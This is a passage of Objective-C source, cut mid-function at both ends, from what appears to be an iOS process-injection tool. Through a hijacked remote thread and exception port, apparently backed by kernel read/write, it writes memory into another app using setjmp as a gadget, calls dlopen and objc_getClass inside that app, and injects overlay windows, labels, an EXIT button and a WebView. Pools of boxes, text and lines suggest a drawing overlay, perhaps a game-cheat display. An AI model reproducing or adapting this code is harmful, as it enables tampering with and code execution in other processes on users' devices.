                            offsetCenterText, &centerText) || !centerText ||
            !RCDuoHUDMessage(logger, error, &context, labelClass, "alloc", 0,
                             0, 0, 0, 0, &centerLabel) ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel, "init", 0,
                             0, 0, 0, 0, &centerLabel) || !centerLabel ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel, "setText:",
                             1, centerText, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel,
                             "setTextColor:", 1, white, 0, 0, 0, NULL) ||
            !RCDuoHUDPreloadDouble(logger, error, &context,
                                   offsetCenterFont) ||
            !RCDuoHUDMessage(logger, error, &context, fontClass,
                             "boldSystemFontOfSize:", 0, 0, 0, 0, 0,
                             &centerFont) || !centerFont ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel, "setFont:",
                             1, centerFont, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel,
                             "setTextAlignment:", 1, 1, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel,
                             "setNumberOfLines:", 1, 0, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, centerLabel,
                             "setTranslatesAutoresizingMaskIntoConstraints:",
                             1, 0, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, window, "addSubview:", 1,
                             centerLabel, 0, 0, 0, NULL) ||
            !RCDuoHUDConstrain(logger, error, &context, centerLabel,
                               "centerXAnchor", winCenterX, window) ||
            !RCDuoHUDConstrain(logger, error, &context, centerLabel,
                               "centerYAnchor", winCenterY, window)) return NO;

        uint64_t bar = 0;
        if (!RCDuoHUDMessage(logger, error, &context, viewClass, "alloc", 0, 0,
                             0, 0, 0, &bar) ||
            !RCDuoHUDMessage(logger, error, &context, bar, "init", 0, 0, 0, 0,
                             0, &bar) || !bar ||
            !RCDuoHUDPreloadDouble(logger, error, &context, offsetBarAlpha) ||
            !RCDuoHUDMessage(logger, error, &context, bar, "setAlpha:", 0, 0,
                             0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bar,
                             "setTranslatesAutoresizingMaskIntoConstraints:",
                             1, 0, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, window, "addSubview:", 1,
                             bar, 0, 0, 0, NULL) ||
            !RCDuoHUDConstrain(logger, error, &context, bar, "leadingAnchor",
                               winLeading, window) ||
            !RCDuoHUDConstrain(logger, error, &context, bar,
                               "trailingAnchor", winTrailing, window) ||
            !RCDuoHUDConstrain(logger, error, &context, bar, "bottomAnchor",
                               winBottom, window)) return NO;
        uint64_t barHeightAnchor = 0, barHeightConstraint = 0;
        if (!RCDuoHUDMessage(logger, error, &context, bar, "heightAnchor", 0,
                             0, 0, 0, 0, &barHeightAnchor) ||
            !barHeightAnchor ||
            !RCDuoHUDPreloadDouble(logger, error, &context,
                                   offsetBarHeight) ||
            !RCDuoHUDMessage(logger, error, &context, barHeightAnchor,
                             "constraintEqualToConstant:", 0, 0, 0, 0, 0,
                             &barHeightConstraint) || !barHeightConstraint ||
            !RCDuoHUDMessage(logger, error, &context, window,
                             "addConstraint:", 1, barHeightConstraint, 0, 0, 0,
                             NULL)) return NO;

        if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive,
                RCDuoHUDPhasePauseSeconds, difftimeFn, runLoopFn, runLoopMode,
                logger, error, @"overlay-phase-2")) return NO;
        if (progress) progress(3);

        // ---- phase 3: bottom label ----
        uint64_t bottomText = 0, bottomLabel = 0, bottomFont = 0;
        uint64_t barCenterX = 0, barCenterY = 0;
        if (!RCDuoHUDString(logger, error, &context, stringClass,
                            offsetBottomText, &bottomText) || !bottomText ||
            !RCDuoHUDMessage(logger, error, &context, labelClass, "alloc", 0,
                             0, 0, 0, 0, &bottomLabel) ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel, "init", 0,
                             0, 0, 0, 0, &bottomLabel) || !bottomLabel ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel, "setText:",
                             1, bottomText, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel,
                             "setTextColor:", 1, white, 0, 0, 0, NULL) ||
            !RCDuoHUDPreloadDouble(logger, error, &context,
                                   offsetBottomFont) ||
            !RCDuoHUDMessage(logger, error, &context, fontClass,
                             "systemFontOfSize:", 0, 0, 0, 0, 0,
                             &bottomFont) || !bottomFont ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel, "setFont:",
                             1, bottomFont, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel,
                             "setTextAlignment:", 1, 1, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel,
                             "setNumberOfLines:", 1, 1, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bottomLabel,
                             "setTranslatesAutoresizingMaskIntoConstraints:",
                             1, 0, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bar, "addSubview:", 1,
                             bottomLabel, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, bar, "centerXAnchor", 0,
                             0, 0, 0, 0, &barCenterX) || !barCenterX ||
            !RCDuoHUDMessage(logger, error, &context, bar, "centerYAnchor", 0,
                             0, 0, 0, 0, &barCenterY) || !barCenterY ||
            !RCDuoHUDConstrain(logger, error, &context, bottomLabel,
                               "centerXAnchor", barCenterX, bar) ||
            !RCDuoHUDConstrain(logger, error, &context, bottomLabel,
                               "centerYAnchor", barCenterY, bar)) return NO;
        overlayWindow = window;
    }

    if (!foundExit) {
        created = YES;
        uint64_t exitLevelNumber = 0, exitIdentifier = 0, title = 0;
        uint64_t button = 0;
        if (!RCDuoHUDMessage(logger, error, &context, windowClass, "alloc", 0,
                             0, 0, 0, 0, &exitWindow) ||
            !exitWindow ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "initWithWindowScene:", 1, scene, 0, 0, 0,
                             &exitWindow) || !exitWindow ||
            !RCDuoHUDMessage(logger, error, &context, numberClass,
                             "numberWithInt:", 1, 1000001, 0, 0, 0,
                             &exitLevelNumber) || !exitLevelNumber ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "setValue:forKey:", 2, exitLevelNumber,
                             keyWindowLevel, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "setValue:forKey:", 2, frameValue, keyFrame, 0, 0,
                             NULL) ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "setHidden:", 1, 1, 0, 0, 0, NULL) ||
            !RCDuoHUDString(logger, error, &context, stringClass,
                            offsetExitIdentifier, &exitIdentifier) ||
            !exitIdentifier ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "setAccessibilityIdentifier:", 1, exitIdentifier,
                             0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, buttonClass,
                             "buttonWithType:", 1, 0, 0, 0, 0, &button) ||
            !button ||
            !RCDuoHUDString(logger, error, &context, stringClass,
                            offsetExitTitle, &title) || !title ||
            !RCDuoHUDMessage(logger, error, &context, button,
                             "setTitle:forState:", 2, title, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, button,
                             "setTitleColor:forState:", 2, white, 0, 0, 0,
                             NULL) ||
            !RCDuoHUDMessage(logger, error, &context, button,
                             "setBackgroundColor:", 1, red, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, button,
                             "setValue:forKey:", 2, frameValue, keyFrame, 0, 0,
                             NULL)) {
            if (error && !*error) *error = RCError(166,
                @"EXIT window creation failed");
            return NO;
        }
        uint64_t actionSelector = RCDuoSelector(signer,
                                                "terminateWithSuccess");
        if (!actionSelector) {
            if (error && !*error) *error = RCError(166,
                @"terminateWithSuccess selector translation failed");
            return NO;
        }
        if (!RCDuoHUDMessage(logger, error, &context, button,
                             "addTarget:action:forControlEvents:", 3, app,
                             actionSelector, 64, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "addSubview:", 1, button, 0, 0, 0, NULL)) {
            if (error && !*error) *error = RCError(166,
                @"EXIT button wiring failed");
            return NO;
        }
    }

    if (created) {
        if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive,
                RCDuoHUDCheckinPauseSeconds, difftimeFn, runLoopFn,
                runLoopMode, logger, error, @"overlay-checkin")) return NO;
    }
    if (overlayWindow &&
        !RCDuoHUDMessage(logger, error, &context, overlayWindow, "setHidden:",
                         1, 0, 0, 0, 0, NULL)) return NO;
    if (exitWindow &&
        !RCDuoHUDMessage(logger, error, &context, exitWindow, "setHidden:", 1,
                         0, 0, 0, 0, NULL)) return NO;
    RCLog(logger,
        @"RC DUO OVERLAY overlay=ON window=0x%016llx exit=0x%016llx created=%d",
        overlayWindow, exitWindow, created);
    return YES;
}

enum {
    RCDuoHudMaxBoxes = 192,
    RCDuoHudMaxTexts = 128,
    RCDuoHudMaxLines = 128,
    RCDuoHudShadowSize = 0x8000,
    RCDuoHudSpillBytes = 80,
};

typedef struct {
    uint64_t view;
    uint64_t layer;
    BOOL created;
    BOOL hidden;
    BOOL hasFrame;
    double x, y, w, h;
    BOOL hasColor;
    uint32_t rgba;
    BOOL hasThickness;
    double thickness;
} RCDuoHudBoxSlot;

typedef struct {
    uint64_t label;
    BOOL created;
    BOOL hidden;
    BOOL hasFrame;
    double x, y, w, h;
    BOOL hasColor;
    uint32_t rgba;
    BOOL hasFont;
    double fontSize;
    BOOL hasText;
    char text[257];
} RCDuoHudTextSlot;

typedef struct {
    uint64_t view;
    BOOL created;
    BOOL hidden;
    BOOL hasGeometry;
    BOOL diagonal;
    double x, y, w, h;
    double length, cx, cy;
    double transform[6];
    BOOL hasColor;
    uint32_t rgba;
} RCDuoHudLineSlot;

static RCDuoHudBoxSlot gRCDuoHudBoxes[RCDuoHudMaxBoxes];
static RCDuoHudTextSlot gRCDuoHudTexts[RCDuoHudMaxTexts];
static RCDuoHudLineSlot gRCDuoHudLines[RCDuoHudMaxLines];
static uint64_t gRCDuoHudWindow = 0;
static uint64_t gRCDuoHudExitWindow = 0;
static uint64_t gRCDuoHudMenuWindow = 0;
static uint64_t gRCDuoHudIconWindow = 0;
static uint64_t gRCDuoHudConfirmWindow = 0;
static uint64_t gRCDuoHudLoggedWindow = 0;
static double gRCDuoHudScreenWidth = 390.0;
static double gRCDuoHudScreenHeight = 844.0;
static double gRCDuoHudIconX = 0.0;
static double gRCDuoHudIconY = 0.0;
static double gRCDuoHudMenuX = 0.0;
static double gRCDuoHudMenuY = 0.0;
static double gRCDuoHudMenuW = 0.0;
static double gRCDuoHudMenuH = 0.0;
static NSString *gRCDuoHudBaseURL;
static uint64_t gRCDuoHudKeyFrame = 0;
static uint64_t gRCDuoHudKeyBounds = 0;
static uint64_t gRCDuoHudKeyCenter = 0;
static uint64_t gRCDuoHudKeyTransform = 0;
static uint64_t gRCDuoHudKeyWindowLevel = 0;
static uint64_t gRCDuoHudClearColor = 0;
static uint64_t gRCDuoHudWhiteColor = 0;
static uint64_t gRCDuoHudRedColor = 0;
static uint64_t gRCDuoHudColorSpace = 0;
static NSMutableDictionary<NSString *, NSNumber *> *gRCDuoHudColorCG;
static NSMutableDictionary<NSString *, NSNumber *> *gRCDuoHudColorUI;
static NSMutableDictionary<NSString *, NSNumber *> *gRCDuoHudFonts;
static NSArray<NSDictionary<NSString *, id> *> *gRCDuoHudPrimitives;
static NSInteger gRCDuoHudAction = 0;

typedef struct {
    RCDuoHUDCallContext call;
    uint64_t objectCreateFn;
    uint64_t colorSpaceFn;
    uint64_t colorCreateFn;
    uint64_t mallocFn;
    uint64_t memsetFn;
    uint64_t setjmpFn;
    uint64_t classApp;
    uint64_t classWindow;
    uint64_t classView;
    uint64_t classLabel;
    uint64_t classButton;
    uint64_t classColor;
    uint64_t classFont;
    uint64_t classString;
    uint64_t classNumber;
    uint64_t classValue;
    uint64_t classURL;
    uint64_t classURLRequest;
    uint64_t passiveClass;
    uint64_t objcGetClassFn;
    uint64_t dlopenFn;
    uint64_t offHudTag;
    uint64_t offExitTag;
    uint64_t offMenuTag;
    uint64_t offIconTag;
    uint64_t offConfirmTag;
    uint64_t offIconTitle;
    uint64_t offPassiveClass;
    uint64_t offExitTitle;
    uint64_t offKeyFrame;
    uint64_t offKeyBounds;
    uint64_t offKeyCenter;
    uint64_t offKeyTransform;
    uint64_t offKeyWindowLevel;
    uint64_t offCGRectType;
    uint64_t offPointType;
    uint64_t offTransformType;
    uint64_t keyFrame;
    uint64_t keyBounds;
    uint64_t keyCenter;
    uint64_t keyTransform;
    uint64_t keyWindowLevel;
    uint64_t buffer;
    uint8_t shadow[RCDuoHudShadowSize];
    size_t length;
    size_t spilled;
} RCDuoHudSession;

static void RCDuoHudResetSessionPool(BOOL resetCaches) {
    memset(gRCDuoHudBoxes, 0, sizeof(gRCDuoHudBoxes));
    memset(gRCDuoHudTexts, 0, sizeof(gRCDuoHudTexts));
    memset(gRCDuoHudLines, 0, sizeof(gRCDuoHudLines));
    gRCDuoHudKeyFrame = 0;
    gRCDuoHudKeyBounds = 0;
    gRCDuoHudKeyCenter = 0;
    gRCDuoHudKeyTransform = 0;
    gRCDuoHudKeyWindowLevel = 0;
    gRCDuoHudClearColor = 0;
    gRCDuoHudWhiteColor = 0;
    gRCDuoHudRedColor = 0;
    gRCDuoHudLoggedWindow = 0;
    if (resetCaches) {
        gRCDuoHudColorSpace = 0;
        gRCDuoHudColorCG = nil;
        gRCDuoHudColorUI = nil;
        gRCDuoHudFonts = nil;
    }
}

static BOOL RCDuoHudAppendBytes(RCDuoHudSession *session, const void *bytes,
                                size_t length, uint64_t *offsetOut) {
    size_t aligned = (session->length + 7) & ~(size_t)7;
    if (aligned + length > sizeof(session->shadow)) return NO;
    session->length = aligned;
    if (bytes && length) memcpy(session->shadow + aligned, bytes, length);
    session->length += length;
    if (offsetOut) *offsetOut = (uint64_t)aligned;
    return YES;
}

static BOOL RCDuoHudAppendCString(RCDuoHudSession *session, const char *text,
                                  uint64_t *offsetOut) {
    if (!text) text = "";
    return RCDuoHudAppendBytes(session, text, strlen(text) + 1, offsetOut);
}

static BOOL RCDuoHudFlush(RCDuoHudSession *session, krw_log_block_t logger,
                          NSError **error) {
    size_t chunks = (session->length + RCDuoHudSpillBytes - 1) /
        RCDuoHudSpillBytes;
    size_t spilledChunks = session->spilled / RCDuoHudSpillBytes;
    for (size_t chunk = spilledChunks; chunk < chunks; ++chunk) {
        uint64_t data[10] = {0};
        size_t offset = chunk * RCDuoHudSpillBytes;
        size_t amount = session->length > offset ?
            session->length - offset : 0;
        if (amount > RCDuoHudSpillBytes) amount = RCDuoHudSpillBytes;
        memcpy(data, session->shadow + offset, amount);
        uint64_t arguments[1] = {session->buffer + offset};
        if (!RCDuoRemoteDispatch(session->call.signer,
                session->call.targetThread,
                session->call.targetOriginalOptions,
                session->call.exceptionPort, session->call.pending,
                session->call.pendingActive, session->setjmpFn, arguments, 1,
                data, 10, NULL, logger, error, @"hud-spill")) {
            return NO;
        }
        session->spilled = (chunk + 1) * RCDuoHudSpillBytes;
    }
    return YES;
}

static BOOL RCDuoHudMsg(RCDuoHudSession *session, krw_log_block_t logger,
                        NSError **error, uint64_t receiver,
                        const char *selector, NSUInteger argumentCount,
                        uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4,
                        uint64_t *result) {
    return RCDuoHUDMessage(logger, error, &session->call, receiver, selector,
                           argumentCount, a1, a2, a3, a4, result);
}

static BOOL RCDuoHudSendFn(RCDuoHudSession *session, krw_log_block_t logger,
                           NSError **error, uint64_t function,
                           const uint64_t *arguments, NSUInteger count,
                           uint64_t *result, NSString *label) {
    return RCDuoHUDSend(logger, error, &session->call, function, arguments,
                        count, result, label);
}

static BOOL RCDuoHudEnsureKeys(RCDuoHudSession *session,
                               krw_log_block_t logger, NSError **error) {
    struct { uint64_t *slot; uint64_t offset; } items[] = {
        {&session->keyFrame, session->offKeyFrame},
        {&session->keyBounds, session->offKeyBounds},
        {&session->keyCenter, session->offKeyCenter},
        {&session->keyTransform, session->offKeyTransform},
        {&session->keyWindowLevel, session->offKeyWindowLevel},
    };
    for (unsigned i = 0; i < sizeof(items) / sizeof(items[0]); ++i) {
        uint64_t value = *items[i].slot;
        if (!value) {
            if (!RCDuoHudMsg(session, logger, error, session->classString,
                             "stringWithUTF8String:", 1,
                             session->buffer + items[i].offset, 0, 0, 0,
                             &value) || !value) {
                return NO;
            }
            *items[i].slot = value;
        }
    }
    gRCDuoHudKeyFrame = session->keyFrame;
    gRCDuoHudKeyBounds = session->keyBounds;
    gRCDuoHudKeyCenter = session->keyCenter;
    gRCDuoHudKeyTransform = session->keyTransform;
    gRCDuoHudKeyWindowLevel = session->keyWindowLevel;
    return YES;
}

static BOOL RCDuoHudLoadKeys(RCDuoHudSession *session) {
    session->keyFrame = gRCDuoHudKeyFrame;
    session->keyBounds = gRCDuoHudKeyBounds;
    session->keyCenter = gRCDuoHudKeyCenter;
    session->keyTransform = gRCDuoHudKeyTransform;
    session->keyWindowLevel = gRCDuoHudKeyWindowLevel;
    return session->keyFrame && session->keyBounds && session->keyCenter &&
        session->keyTransform && session->keyWindowLevel;
}

static BOOL RCDuoHudMakeValue(RCDuoHudSession *session,
                              krw_log_block_t logger, NSError **error,
                              const void *bytes, size_t size,
                              uint64_t objcTypeOffset, uint64_t *valueOut) {
    uint64_t dataOffset = 0;
    if (!RCDuoHudAppendBytes(session, bytes, size, &dataOffset)) {
        if (error) *error = RCError(166, @"HUD staging buffer overflow");
        return NO;
    }
    if (!RCDuoHudFlush(session, logger, error)) return NO;
    return RCDuoHudMsg(session, logger, error, session->classValue,
                       "valueWithBytes:objCType:", 2,
                       session->buffer + dataOffset,
                       session->buffer + objcTypeOffset, 0, 0, valueOut) &&
        *valueOut != 0;
}

static BOOL RCDuoHudApplyFrame(RCDuoHudSession *session,
                               krw_log_block_t logger, NSError **error,
                               uint64_t view, double x, double y, double w,
                               double h) {
    double rect[4] = {x, y, w, h};
    uint64_t value = 0;
    if (!RCDuoHudMakeValue(session, logger, error, rect, sizeof(rect),
                           session->offCGRectType, &value)) return NO;
    return RCDuoHudMsg(session, logger, error, view, "setValue:forKey:", 2,
                       value, session->keyFrame, 0, 0, NULL);
}

static BOOL RCDuoHudApplyBounds(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                uint64_t view, double x, double y, double w,
                                double h) {
    double rect[4] = {x, y, w, h};
    uint64_t value = 0;
    if (!RCDuoHudMakeValue(session, logger, error, rect, sizeof(rect),
                           session->offCGRectType, &value)) return NO;
    return RCDuoHudMsg(session, logger, error, view, "setValue:forKey:", 2,
                       value, session->keyBounds, 0, 0, NULL);
}

static BOOL RCDuoHudApplyCenter(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                uint64_t view, double cx, double cy) {
    double point[2] = {cx, cy};
    uint64_t value = 0;
    if (!RCDuoHudMakeValue(session, logger, error, point, sizeof(point),
                           session->offPointType, &value)) return NO;
    return RCDuoHudMsg(session, logger, error, view, "setValue:forKey:", 2,
                       value, session->keyCenter, 0, 0, NULL);
}

static BOOL RCDuoHudApplyTransform(RCDuoHudSession *session,
                                   krw_log_block_t logger, NSError **error,
                                   uint64_t view, const double transform[6]) {
    uint64_t value = 0;
    if (!RCDuoHudMakeValue(session, logger, error, transform,
                           sizeof(double) * 6, session->offTransformType,
                           &value)) return NO;
    return RCDuoHudMsg(session, logger, error, view, "setValue:forKey:", 2,
                       value, session->keyTransform, 0, 0, NULL);
}

static BOOL RCDuoHudEnsureColor(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                uint32_t rgba, uint64_t *cgOut,
                                uint64_t *uiOut) {
    if (!gRCDuoHudColorCG) gRCDuoHudColorCG = [NSMutableDictionary dictionary];
    if (!gRCDuoHudColorUI) gRCDuoHudColorUI = [NSMutableDictionary dictionary];
    NSString *key = [NSString stringWithFormat:@"%08X", rgba];
    NSNumber *cgCached = gRCDuoHudColorCG[key];
    NSNumber *uiCached = gRCDuoHudColorUI[key];
    if (cgCached && uiCached) {
        if (cgOut) *cgOut = cgCached.unsignedLongLongValue;
        if (uiOut) *uiOut = uiCached.unsignedLongLongValue;
        return YES;
    }
    if (!gRCDuoHudColorSpace) {
        uint64_t args[1] = {0};
        uint64_t space = 0;
        if (!RCDuoHudSendFn(session, logger, error, session->colorSpaceFn,
                            args, 0, &space, @"hud-colorspace") || !space) {
            return NO;
        }
        gRCDuoHudColorSpace = space;
    }
    double components[4] = {
        (double)((rgba >> 24) & 0xFFu) / 255.0,
        (double)((rgba >> 16) & 0xFFu) / 255.0,
        (double)((rgba >> 8) & 0xFFu) / 255.0,
        (double)(rgba & 0xFFu) / 255.0,
    };
    uint64_t offset = 0;
    if (!RCDuoHudAppendBytes(session, components, sizeof(components),
                             &offset)) return NO;
    if (!RCDuoHudFlush(session, logger, error)) return NO;
    uint64_t args[2] = {gRCDuoHudColorSpace, session->buffer + offset};
    uint64_t cg = 0, ui = 0;
    if (!RCDuoHudSendFn(session, logger, error, session->colorCreateFn, args,
                        2, &cg, @"hud-cgcolor") || !cg) return NO;
    if (!RCDuoHudMsg(session, logger, error, session->classColor,
                     "colorWithCGColor:", 1, cg, 0, 0, 0, &ui) || !ui) {
        return NO;
    }
    gRCDuoHudColorCG[key] = @(cg);
    gRCDuoHudColorUI[key] = @(ui);
    if (cgOut) *cgOut = cg;
    if (uiOut) *uiOut = ui;
    return YES;
}

static BOOL RCDuoHudEnsureFont(RCDuoHudSession *session,
                               krw_log_block_t logger, NSError **error,
                               double size, uint64_t *fontOut) {
    if (!gRCDuoHudFonts) gRCDuoHudFonts = [NSMutableDictionary dictionary];
    NSString *key = [NSString stringWithFormat:@"%.2f", size];
    NSNumber *cached = gRCDuoHudFonts[key];
    if (cached) {
        *fontOut = cached.unsignedLongLongValue;
        return YES;
    }
    char number[64];
    snprintf(number, sizeof(number), "%.2f", size);
    uint64_t offset = 0;
    if (!RCDuoHudAppendCString(session, number, &offset)) return NO;
    if (!RCDuoHudFlush(session, logger, error)) return NO;
    uint64_t arguments[1] = {session->buffer + offset};
    if (!RCDuoHudSendFn(session, logger, error, session->call.atofFn,
                        arguments, 1, NULL, @"hud-atof")) return NO;
    uint64_t font = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classFont,
                     "systemFontOfSize:", 0, 0, 0, 0, 0, &font) || !font) {
        return NO;
    }
    gRCDuoHudFonts[key] = @(font);
    *fontOut = font;
    return YES;
}

static BOOL RCDuoHudSetDoubleProperty(RCDuoHudSession *session,
                                      krw_log_block_t logger,
                                      NSError **error, uint64_t receiver,
                                      const char *selector, double value) {
    char number[64];
    snprintf(number, sizeof(number), "%.4f", value);
    uint64_t offset = 0;
    if (!RCDuoHudAppendCString(session, number, &offset)) return NO;
    if (!RCDuoHudFlush(session, logger, error)) return NO;
    uint64_t arguments[1] = {session->buffer + offset};
    if (!RCDuoHudSendFn(session, logger, error, session->call.atofFn,
                        arguments, 1, NULL, @"hud-atof")) return NO;
    return RCDuoHudMsg(session, logger, error, receiver, selector, 0, 0, 0, 0,
                       0, NULL);
}

static BOOL RCDuoHudFetchStandardColors(RCDuoHudSession *session,
                                        krw_log_block_t logger,
                                        NSError **error) {
    if (!gRCDuoHudClearColor) {
        if (!RCDuoHudMsg(session, logger, error, session->classColor,
                         "clearColor", 0, 0, 0, 0, 0,
                         &gRCDuoHudClearColor) || !gRCDuoHudClearColor) {
            return NO;
        }
    }
    if (!gRCDuoHudWhiteColor) {
        if (!RCDuoHudMsg(session, logger, error, session->classColor,
                         "whiteColor", 0, 0, 0, 0, 0,
                         &gRCDuoHudWhiteColor) || !gRCDuoHudWhiteColor) {
            return NO;
        }
    }
    if (!gRCDuoHudRedColor) {
        if (!RCDuoHudMsg(session, logger, error, session->classColor,
                         "redColor", 0, 0, 0, 0, 0,
                         &gRCDuoHudRedColor) || !gRCDuoHudRedColor) {
            return NO;
        }
    }
    return YES;
}

static BOOL RCDuoHudLookupRemoteClass(RCDuoHudSession *session,
                                      krw_log_block_t logger, NSError **error,
                                      const char *name, uint64_t *classOut) {
    uint64_t offset = 0;
    if (!RCDuoHudAppendCString(session, name, &offset)) return NO;
    if (!RCDuoHudFlush(session, logger, error)) return NO;
    uint64_t cls = 0;
    if (!RCDuoHUDLookupClass(logger, error, &session->call,
                             session->objcGetClassFn, offset, &cls)) {
        return NO;
    }
    if (classOut) *classOut = cls;
    return YES;
}

static BOOL RCDuoHudCreateWebView(RCDuoHudSession *session,
                                  krw_log_block_t logger, NSError **error,
                                  double width, double height,
                                  NSString *urlString, uint64_t window,
                                  BOOL transparent, uint64_t *webViewOut,
                                  NSString **kindOut) {
    uint64_t wkClass = 0, wkConfigClass = 0, uiWebClass = 0;
    RCDuoHudLookupRemoteClass(session, logger, error, "WKWebView", &wkClass);
    RCLog(logger, @"RC DUO HUD probe objc_getClass(WKWebView)=0x%llx",
          wkClass);
    if (!wkClass && session->dlopenFn) {
        uint64_t pathOffset = 0;
        if (RCDuoHudAppendCString(session,
                "/System/Library/Frameworks/WebKit.framework/WebKit",
                &pathOffset) && RCDuoHudFlush(session, logger, error)) {
            uint64_t arguments[2] = {session->buffer + pathOffset, 2};
            uint64_t handle = 0;
            BOOL ok = RCDuoHudSendFn(session, logger, error,
                                     session->dlopenFn, arguments, 2, &handle,
                                     @"hud-dlopen-webkit");
            RCLog(logger,
                @"RC DUO HUD probe dlopen(WebKit.framework)=0x%llx ok=%d",
                handle, ok ? 1 : 0);
            if (ok) {
                RCDuoHudLookupRemoteClass(session, logger, error, "WKWebView",
                                          &wkClass);
                RCLog(logger,
                    @"RC DUO HUD probe objc_getClass(WKWebView) after dlopen=0x%llx",
                    wkClass);
            }
        }
    }
    RCDuoHudLookupRemoteClass(session, logger, error,
                              "WKWebViewConfiguration", &wkConfigClass);
    RCDuoHudLookupRemoteClass(session, logger, error, "UIWebView",
                              &uiWebClass);
    RCLog(logger,
        @"RC DUO HUD probe WKWebView=0x%llx WKWebViewConfiguration=0x%llx UIWebView=0x%llx",
        wkClass, wkConfigClass, uiWebClass);

    uint64_t urlOffset = 0, url = 0, request = 0;
    if (!RCDuoHudAppendCString(session, urlString.UTF8String, &urlOffset) ||
        !RCDuoHudFlush(session, logger, error) ||
        !RCDuoHudMsg(session, logger, error, session->classURL,
                     "URLWithString:", 1, session->buffer + urlOffset, 0, 0, 0,
                     &url) || !url ||
        !RCDuoHudMsg(session, logger, error, session->classURLRequest,
                     "requestWithURL:", 1, url, 0, 0, 0, &request) ||
        !request) {
        if (error && !*error) *error = RCError(166,
            @"overlay WebView URL/NSURLRequest creation failed");
        return NO;
    }

    uint64_t webView = 0;
    NSString *kind = nil;
    if (wkClass && wkConfigClass) {
        uint64_t config = 0;
        if (!RCDuoHudMsg(session, logger, error, wkConfigClass, "alloc", 0, 0,
                         0, 0, 0, &config) || !config ||
            !RCDuoHudMsg(session, logger, error, config, "init", 0, 0, 0, 0,
                         0, &config) || !config) {
            config = 0;
        }
        if (config) {
            uint64_t allocated = 0;
            if (!RCDuoHudMsg(session, logger, error, wkClass, "alloc", 0, 0, 0,
                             0, 0, &allocated) || !allocated) {
                RCLog(logger, @"RC DUO HUD WKWebView alloc failed");
            }
            // Seed d0-d3 with CGRect {0,0,width,height} via UIView bounds, then
            // call initWithFrame:configuration: immediately (FP regs persist
            // across one RemoteCall dispatch, same mechanism as atof/d0).
            double rect[4] = {0.0, 0.0, width, height};
            uint64_t tempView = 0, frameValue = 0;
            if (allocated &&
                RCDuoHudMsg(session, logger, error, session->classView, "alloc",
                            0, 0, 0, 0, 0, &tempView) && tempView &&
                RCDuoHudMsg(session, logger, error, tempView, "init", 0, 0, 0,
                            0, 0, &tempView) && tempView &&
                RCDuoHudMakeValue(session, logger, error, rect, sizeof(rect),
                                  session->offCGRectType, &frameValue) &&
                RCDuoHudMsg(session, logger, error, tempView,
                            "setValue:forKey:", 2, frameValue, session->keyFrame,
                            0, 0, NULL)) {
                (void)RCDuoHudMsg(session, logger, error, tempView, "bounds", 0,
                                  0, 0, 0, 0, NULL);
                uint64_t initialized = 0;
                if (RCDuoHudMsg(session, logger, error, allocated,
                                "initWithFrame:configuration:", 1, config, 0, 0,
                                0, &initialized) && initialized) {
                    webView = initialized;
                }
            }
            if (webView) {
                kind = @"WKWebView";
                if (!RCDuoHudApplyFrame(session, logger, error, webView, 0.0,
                                        0.0, width, height)) {
                    webView = 0;
                    kind = nil;
                }
            }
            if (!webView) {
                RCLog(logger,
                    @"RC DUO HUD WKWebView init failed (config=0x%llx); trying UIWebView fallback",
                    config);
            }
        }
    }
    if (!webView && uiWebClass) {
        uint64_t allocated = 0;
        if (RCDuoHudMsg(session, logger, error, uiWebClass, "alloc", 0, 0, 0,
                        0, 0, &allocated) && allocated) {
            double rect[4] = {0.0, 0.0, width, height};
            uint64_t tempView = 0, frameValue = 0, initialized = 0;
            if (RCDuoHudMsg(session, logger, error, session->classView, "alloc",
                            0, 0, 0, 0, 0, &tempView) && tempView &&
                RCDuoHudMsg(session, logger, error, tempView, "init", 0, 0, 0,
                            0, 0, &tempView) && tempView &&
                RCDuoHudMakeValue(session, logger, error, rect, sizeof(rect),
                                  session->offCGRectType, &frameValue) &&
                RCDuoHudMsg(session, logger, error, tempView,
                            "setValue:forKey:", 2, frameValue, session->keyFrame,
                            0, 0, NULL)) {
                (void)RCDuoHudMsg(session, logger, error, tempView, "bounds", 0,
                                  0, 0, 0, 0, NULL);
